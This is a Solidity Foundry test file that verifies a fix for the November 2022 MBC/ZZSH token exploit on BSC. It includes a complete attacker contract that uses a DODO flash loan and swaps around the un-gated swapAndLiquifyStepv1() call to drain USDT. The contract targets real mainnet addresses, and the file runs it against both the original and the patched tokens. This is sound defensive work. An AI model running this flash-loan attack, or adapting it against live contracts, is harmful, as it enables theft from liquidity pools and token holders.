// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the MBC / ZZSH (Nov 2022) un-gated swapAndLiquifyStepv1().
//
// The fix (patch/fix.diff): swapAndLiquifyStepv1() starts with require(_tokenOwner == msg.sender),
// the check rescueToken() already uses, in both MBC and ZZSH. (The Ownable owner of both
// tokens was already 0x...dEaD at the fork block, so onlyOwner would disable the function.)
// The patched runtimes in patch/runtime/<address>.hex are the patched sources (patch/src/...) compiled with the on-chain contracts' exact compiler
// settings; they are built by crypto-training's scripts/build-poc-patch.mjs and are the
// same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-11-MBC_ZZSH_exp -vv

interface IFeeToken is IERC20 {
    function swapAndLiquifyStepv1() external;
}

IERC20 constant USDT_TOKEN = IERC20(0x55d398326f99059fF775485246999027B3197955);
IFeeToken constant MBC = IFeeToken(0x4E87880A72f6896E7e0a635A5838fFc89b13bd17);
IFeeToken constant ZZSH = IFeeToken(0xeE04a3f9795897fd74b7F04Bb299Ba25521606e6);
address constant DODO = 0x9ad32e3054268B849b84a8dBcC7c8f7c52E4e69A;
Uni_Router_V2 constant ROUTER = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
Uni_Pair_V2 constant MBC_PAIR = Uni_Pair_V2(0x5b1Bf836fba1836Ca7ffCE26f155c75dBFa4aDF1);
Uni_Pair_V2 constant ZZSH_PAIR = Uni_Pair_V2(0x33CCA0E0CFf617a2aef1397113E779E42a06a74A);

/// The DeFiHackLabs attack from test/MBC_ZZSH_exp.sol (testExploit + DPPFlashLoanCall),
/// moved into its own contract so it can run against both versions.
contract MBCZZSHAttacker {
    uint256 dodoFlashLoanAmount;

    function run() external {
        USDT_TOKEN.approve(address(ROUTER), type(uint256).max);
        MBC.approve(address(ROUTER), type(uint256).max);
        ZZSH.approve(address(ROUTER), type(uint256).max);
        dodoFlashLoanAmount = USDT_TOKEN.balanceOf(DODO);
        DVM(DODO).flashLoan(0, dodoFlashLoanAmount, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        address[] memory path = new address[](2);
        path[0] = address(USDT_TOKEN);
        path[1] = address(MBC);
        uint256[] memory values = ROUTER.getAmountsOut(150_000 * 10 ** 18, path);
        USDT_TOKEN.transfer(address(MBC_PAIR), 150_000 * 10 ** 18);
        MBC_PAIR.swap(values[1], 0, address(this), "");

        MBC.swapAndLiquifyStepv1();

        USDT_TOKEN.transfer(address(MBC_PAIR), 1001); // function() _isAddLiquidityV1()
        MBC.transfer(address(MBC_PAIR), MBC.balanceOf(address(this)));
        (uint256 MBCReserve,,) = MBC_PAIR.getReserves();
        uint256 amountIn = MBC.balanceOf(address(MBC_PAIR)) - MBCReserve;
        path[0] = address(MBC);
        path[1] = address(USDT_TOKEN);
        values = ROUTER.getAmountsOut(amountIn, path);
        MBC_PAIR.swap(0, values[1], address(this), "");

        path[0] = address(USDT_TOKEN);
        path[1] = address(ZZSH);
        values = ROUTER.getAmountsOut(150_000 * 10 ** 18, path);
        USDT_TOKEN.transfer(address(ZZSH_PAIR), 150_000 * 10 ** 18);
        ZZSH_PAIR.swap(0, values[1], address(this), "");

        ZZSH.swapAndLiquifyStepv1();

        USDT_TOKEN.transfer(address(ZZSH_PAIR), 1001); // function() _isAddLiquidityV1()
        ZZSH.transfer(address(ZZSH_PAIR), ZZSH.balanceOf(address(this)));
        (, uint256 ZZSHReserve,) = ZZSH_PAIR.getReserves();
        amountIn = ZZSH.balanceOf(address(ZZSH_PAIR)) - ZZSHReserve;
        path[0] = address(ZZSH);
        path[1] = address(USDT_TOKEN);
        values = ROUTER.getAmountsOut(amountIn, path);
        ZZSH_PAIR.swap(values[1], 0, address(this), "");

        USDT_TOKEN.transfer(DODO, dodoFlashLoanAmount);
    }
}

contract MBCZZSHPatchTest is Test {
    string constant MBC_RUNTIME = "patch/runtime/0x4e87880a72f6896e7e0a635a5838ffc89b13bd17.hex";
    string constant ZZSH_RUNTIME = "patch/runtime/0xee04a3f9795897fd74b7f04bb299ba25521606e6.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 23_474_460);
        vm.label(address(MBC), "MBC");
        vm.label(address(ZZSH), "ZZSH");
        vm.label(address(MBC_PAIR), "MBC/USDT pair");
        vm.label(address(ZZSH_PAIR), "ZZSH/USDT pair");
        vm.label(DODO, "DODO");
    }

    function _applyPatch() internal {
        vm.etch(address(MBC), vm.parseBytes(vm.trim(vm.readFile(MBC_RUNTIME))));
        vm.etch(address(ZZSH), vm.parseBytes(vm.trim(vm.readFile(ZZSH_RUNTIME))));
    }

    /// Control: on the original code the sandwich around swapAndLiquifyStepv1() profits.
    function test_vulnerable_attackProfits() public {
        MBCZZSHAttacker attacker = new MBCZZSHAttacker();
        uint256 dodoBefore = USDT_TOKEN.balanceOf(DODO);
        attacker.run();
        uint256 profit = USDT_TOKEN.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        assertGt(profit, 5_900 ether, "vulnerable tokens should be exploitable");
        assertEq(USDT_TOKEN.balanceOf(DODO), dodoBefore, "flash loan repaid");
    }

    /// Same attack, patched MBC and ZZSH: the inject step reverts and the whole
    /// flash-loaned transaction unwinds. No USDT leaves the pairs or the token contracts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        MBCZZSHAttacker attacker = new MBCZZSHAttacker();
        uint256 dodoBefore = USDT_TOKEN.balanceOf(DODO);
        uint256 mbcPairBefore = USDT_TOKEN.balanceOf(address(MBC_PAIR));
        uint256 zzshPairBefore = USDT_TOKEN.balanceOf(address(ZZSH_PAIR));
        uint256 mbcFeesBefore = USDT_TOKEN.balanceOf(address(MBC));
        uint256 zzshFeesBefore = USDT_TOKEN.balanceOf(address(ZZSH));
        emit log_named_decimal_uint("patched: MBC contract USDT (fees)", mbcFeesBefore, 18);
        emit log_named_decimal_uint("patched: MBC/USDT pair USDT", mbcPairBefore, 18);

        vm.expectRevert(bytes("")); // require(_tokenOwner == msg.sender) has no message
        attacker.run();

        assertEq(USDT_TOKEN.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(USDT_TOKEN.balanceOf(DODO), dodoBefore, "DODO pool untouched");
        assertEq(USDT_TOKEN.balanceOf(address(MBC_PAIR)), mbcPairBefore, "MBC pair keeps its USDT");
        assertEq(USDT_TOKEN.balanceOf(address(ZZSH_PAIR)), zzshPairBefore, "ZZSH pair keeps its USDT");
        assertEq(USDT_TOKEN.balanceOf(address(MBC)), mbcFeesBefore, "MBC keeps its fee USDT");
        assertEq(USDT_TOKEN.balanceOf(address(ZZSH)), zzshFeesBefore, "ZZSH keeps its fee USDT");
    }

    /// The ZZSH leg is closed on its own too: an outsider cannot trigger the add there either.
    function test_patched_zzshOutsiderCallReverts() public {
        _applyPatch();
        address outsider = makeAddr("outsider");
        vm.prank(outsider);
        vm.expectRevert(bytes(""));
        ZZSH.swapAndLiquifyStepv1();
    }

    // _tokenOwner (storage slot 8 in both tokens; it also receives the LP and may call rescueToken)
    address constant MBC_TOKEN_OWNER = 0x77bAC6826BD30E01c5dF4C0810B1e01F2AdaecB4;
    address constant ZZSH_TOKEN_OWNER = 0xCdC0B32AB15D1F5ECdC5Aa51d0F9ed98B18a1562;

    /// The patch keeps the function usable by the token owner: it still folds the contract's
    /// USDT and tokens into the pair, with the LP going to the token owner as before.
    function test_patched_tokenOwnerCanStillAddFeeLiquidity() public {
        _applyPatch();
        assertEq(address(uint160(uint256(vm.load(address(MBC), bytes32(uint256(8)))))), MBC_TOKEN_OWNER);
        assertEq(address(uint160(uint256(vm.load(address(ZZSH), bytes32(uint256(8)))))), ZZSH_TOKEN_OWNER);
        _ownerAdds(MBC, address(MBC_PAIR), MBC_TOKEN_OWNER, "MBC");
        _ownerAdds(ZZSH, address(ZZSH_PAIR), ZZSH_TOKEN_OWNER, "ZZSH");
    }

    function _ownerAdds(IFeeToken token, address pair, address owner, string memory name) internal {
        uint256 lpOwnerBefore = IERC20(pair).balanceOf(owner);
        uint256 fees = USDT_TOKEN.balanceOf(address(token));
        uint256 pairUsdtBefore = USDT_TOKEN.balanceOf(pair);
        uint256 lpBefore = IERC20(pair).totalSupply();
        emit log_named_address(string.concat(name, " token owner"), owner);
        emit log_named_decimal_uint(string.concat(name, " contract USDT before"), fees, 18);

        vm.prank(owner);
        token.swapAndLiquifyStepv1();

        uint256 added = USDT_TOKEN.balanceOf(pair) - pairUsdtBefore;
        emit log_named_decimal_uint(string.concat(name, " USDT added to pair"), added, 18);
        assertGt(added, 0, "owner-triggered add still deposits USDT");
        assertEq(added, fees - USDT_TOKEN.balanceOf(address(token)), "USDT moved from the token to the pair");
        assertGt(IERC20(pair).totalSupply(), lpBefore, "LP minted");
        assertGt(IERC20(pair).balanceOf(owner), lpOwnerBefore, "LP goes to the token owner");
    }

    /// Ordinary trading is unaffected: a user can still buy MBC on the patched token.
    function test_patched_buyStillWorks() public {
        _applyPatch();
        address user = makeAddr("user");
        deal(address(USDT_TOKEN), user, 1_000 ether);
        vm.startPrank(user);
        USDT_TOKEN.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(USDT_TOKEN);
        path[1] = address(MBC);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(1_000 ether, 0, path, user, block.timestamp);
        vm.stopPrank();
        emit log_named_decimal_uint("user MBC bought for 1,000 USDT", MBC.balanceOf(user), 18);
        assertGt(MBC.balanceOf(user), 0, "buy works");
    }
}
